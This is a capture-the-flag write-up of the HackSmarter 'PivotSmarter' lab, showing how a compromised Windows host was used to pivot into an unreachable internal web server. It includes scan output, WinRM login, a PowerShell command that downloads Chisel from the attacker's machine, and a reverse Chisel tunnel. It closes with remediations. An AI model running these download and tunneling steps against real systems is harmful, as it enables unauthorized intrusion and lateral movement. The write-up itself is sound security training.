+++
date = '2026-12-14T19:27:44+03:00'
draft = false
title = 'PivotSmarter — HackSmarter'
tags = ["HackSmarter", "Windows", "Linux", "Easy", "Pivoting", "Tunneling", "Chisel", "WinRM", "SSH", "Gobuster", "Lateral Movement", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

PivotSmarter is an easy HackSmarter lab centered on network pivoting. I was given credentials for a Windows Server and for a web server whose port 80 was not reachable from my attack machine. I used the Windows Server as the bridge: I authenticated to it over WinRM, uploaded Chisel, and built a reverse tunnel that mapped my local port 8080 to port 80 on the internal web server. Through that tunnel I enumerated the site, discovered a login page, and authenticated with the provided credentials to retrieve the flag.

## Step 1: Reconnaissance and Enumeration

I began by scanning the web server (10.0.19.67). Only SSH was exposed, and password authentication was disabled, so there was no direct path to the web service on port 80 from my machine.

```
nmap -sV -sC -p- 10.0.19.67
```

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 63:ba:97:ce:ab:88:40:7d:a1:74:52:8a:11:ae:d7:fc (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBFb6DRiCBhyiBkv4F8fELVQDdNaTH04RCR2Br0nz2m1G2tzZjiDr8vya4ud6j7whwSz+j4uQhQpoaAhAgOUOCsg=
|   256 6d:98:3c:f4:49:01:5f:58:d0:e8:4d:7f:b6:56:95:37 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB/LmxsnG+pgRYQN/yKP8Kyoiz4M7hPbH+tGda6+jfnw
```

**Key Findings:**

- Port 80 on the web server was not reachable from my attack machine.
- Only SSH (22) was open, with password authentication disabled.
- A pivot host was required to reach the internal web service.

![](web-server-nmap.png)

Next I scanned the Windows Server (10.0.31.201), which was the machine I had credentials for.

```
nmap -sV -sC -p- 10.0.31.201
```

```
PORT     STATE SERVICE       REASON          VERSION
135/tcp  open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds? syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=EC2AMAZ-IIE0STR
| Issuer: commonName=EC2AMAZ-IIE0STR
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-07T08:36:30
| Not valid after:  2027-06-08T08:36:30
| MD5:     e3f8 8d01 3c57 e598 bcc3 b03b 40d1 85bb
| SHA-1:   df22 1ca4 00dd bbf7 a9af 5dc6 5a6e e5e5 7f34 e752
| SHA-256: f31e b4e4 1c6a 4b51 85bf a1b8 6397 bc42 aa10 3911 1e40 d402 e0b7 aa6e 52b7 5597
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQEpUHEE74WLdCkaOZZ59LijANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9FQzJBTUFaLUlJRTBTVFIwHhcNMjYxMjA3MDgzNjMwWhcNMjcw
| NjA4MDgzNjMwWjAaMRgwFgYDVQQDEw9FQzJBTUFaLUlJRTBTVFIwggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDFCOhf8uKpjYJJg/iszviRHoWNGtiLxeGh
| 6v3xnga4VbUs4t1XuRHo6FN6pVoLGvUuCvx7a4OIYF9wTulbf+4+U/o3/zBl4HY1
| 70QJdJARGPeXY1OUBm/rus9amJA/0RLFiJ8bWWWKyvyBxE+6lKZ9tySlqvY+4+lY
| HQNOkeYvaI8cvOjTeToHIrehc1KM1BvcJKSb0niuB67g8A31X3d4ApckPGutJz6M
| 9qDlatprl/GbVUx92e0OtkLw/AstufzUcHOadFELTZ0lBp9Gv7+J6yqgoJk9QIhc
| mzoAqWUgiXZ8TBD4R+T5oZrylXypvWP1PeZpdsbGW1xGokDEd/qdAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1uDdGQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAcDED+L2e2tSca9WH0onPOALiMN+PrB/g+JuVjPwM+QR3D6ZjZYxujXMK
| K/N/8Dc7IZsQbPgNC0ZIp1JERxGyVxlD7ZksEHHeYjBMSfUZzfkcMdoRTn13vTWU
| VsHpShoYuaSkOtRI7yUh5FAc+XnIrVu7Rp2bKl/dnfhj++WGrbJqEiFjcOgiYauS
| qFaQd75gFxR09GdMaxQvBBMjlqeKegm21TEoYwhc98bQ85rAEs0BKXdccSK3ICaR
| ZLouPSmIMuYg5O79Kc4WFBSZwqaZkq8TlkYr72q18WkYEIFnAc1fRl4i7/z126nb
| j8HPDeAUFNJTbvE3O21MkWI2qTHdPQ==
|_-----END CERTIFICATE-----
| rdp-ntlm-info:
|   Target_Name: EC2AMAZ-IIE0STR
|   NetBIOS_Domain_Name: EC2AMAZ-IIE0STR
|   NetBIOS_Computer_Name: EC2AMAZ-IIE0STR
|   DNS_Domain_Name: EC2AMAZ-IIE0STR
|   DNS_Computer_Name: EC2AMAZ-IIE0STR
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-08T08:42:16+00:00
|_ssl-date: 2026-12-08T08:42:25+00:00; +3s from scanner time.
5985/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

**Key Findings:**

- SMB (445), RPC (135), RDP (3389), and WinRM (5985) were open.
- The host was `EC2AMAZ-IIE0STR`, running Windows Server 2022 (Build 20348).
- WinRM on port 5985 was the cleanest route in with the supplied credentials.

## Step 2: Initial Access to the Windows Server

I tested the provided credentials against WinRM using **NetExec**, which confirmed administrative access.

```
nxc winrm 10.0.31.201 -u j.smith -p '<REDACTED>'
```

```
WINRM       10.0.31.201     5985   EC2AMAZ-IIE0STR  [*] Windows Server 2022 Build 20348 (name:EC2AMAZ-IIE0STR) (domain:EC2AMAZ-IIE0STR)
WINRM       10.0.31.201     5985   EC2AMAZ-IIE0STR  [+] EC2AMAZ-IIE0STR\j.smith:<REDACTED> (Pwn3d!)
```

Once inside the WinRM session, I made a curl request to confirm that this host could reach the web server that was hidden from my attack machine.

![](winrm-access.png)

## Step 3: Building the Pivot with Chisel

I chose Chisel to forward the internal web service back to my machine. I hosted the binary with a simple Python HTTP server and downloaded it onto the Windows host with PowerShell.

```
python3 -m http.server
```

```
iwr -Uri "http://<my-ip>:8000/Chisel.exe" -OutFile Chisel.exe
```

![](chisel-download.png)

![](chisel-on-host.png)

I started Chisel on my attack machine in reverse-server mode.

```
chisel server --port 8000 --reverse
```

![](chisel-server.png)

Then I connected from the Windows host, asking Chisel to expose the web server's port 80 on my localhost port 8080.

```
.\chisel.exe client <my-ip>:8000 R:8080:10.0.19.67:80
```

![](chisel-tunnel.png)

I verified that the requests were going through the tunnel with a HEAD request.

```
curl -I localhost:8080
```

![](curl-tunnel-test.png)

## Step 4: Web Server Enumeration and Login

Visiting `http://localhost:8080` returned the default Apache page, confirming the tunnel was working and serving the internal site.

![](apache-default-page.png)

The challenge hinted at a login page, so I ran a directory brute-force with **Gobuster** against the tunneled port.

```
gobuster dir -u http://localhost:8080/ -w /usr/share/wordlists/dirb/common.txt -x .html,.php
```

![](gobuster-directories.png)

I discovered `login.html`, visited it, and authenticated with the provided web server credentials (`t.ramsbey` / `<REDACTED>`) to retrieve the flag.

![](login-page.png)

![](flag.png)

## Conclusion

This lab walked through a straightforward pivot from a compromised Windows host into an otherwise unreachable internal web service:

1. Reconnaissance showed the web server exposed only SSH, with port 80 unreachable from my machine.
2. The supplied credentials granted WinRM access to the Windows Server.
3. I transferred Chisel to the Windows host and started a reverse server on my machine.
4. A reverse tunnel mapped my local port 8080 to the web server's port 80.
5. Gobuster found `login.html`, and the provided credentials logged me in to capture the flag.

To secure the environment, the following remediations are recommended:

- **Restrict WinRM access** to dedicated management networks and enforce strong, unique passwords.
- **Segment internal services** so web servers are not exposed to untrusted networks without a controlled gateway.
- **Monitor for tunneling tools** such as Chisel and investigate unexpected outbound reverse connections from servers.
- **Apply least privilege** to accounts that can authenticate to infrastructure hosts, limiting the value of a single credential pair.
- **Remove default web content** and protect login pages with rate limiting and account lockout controls.
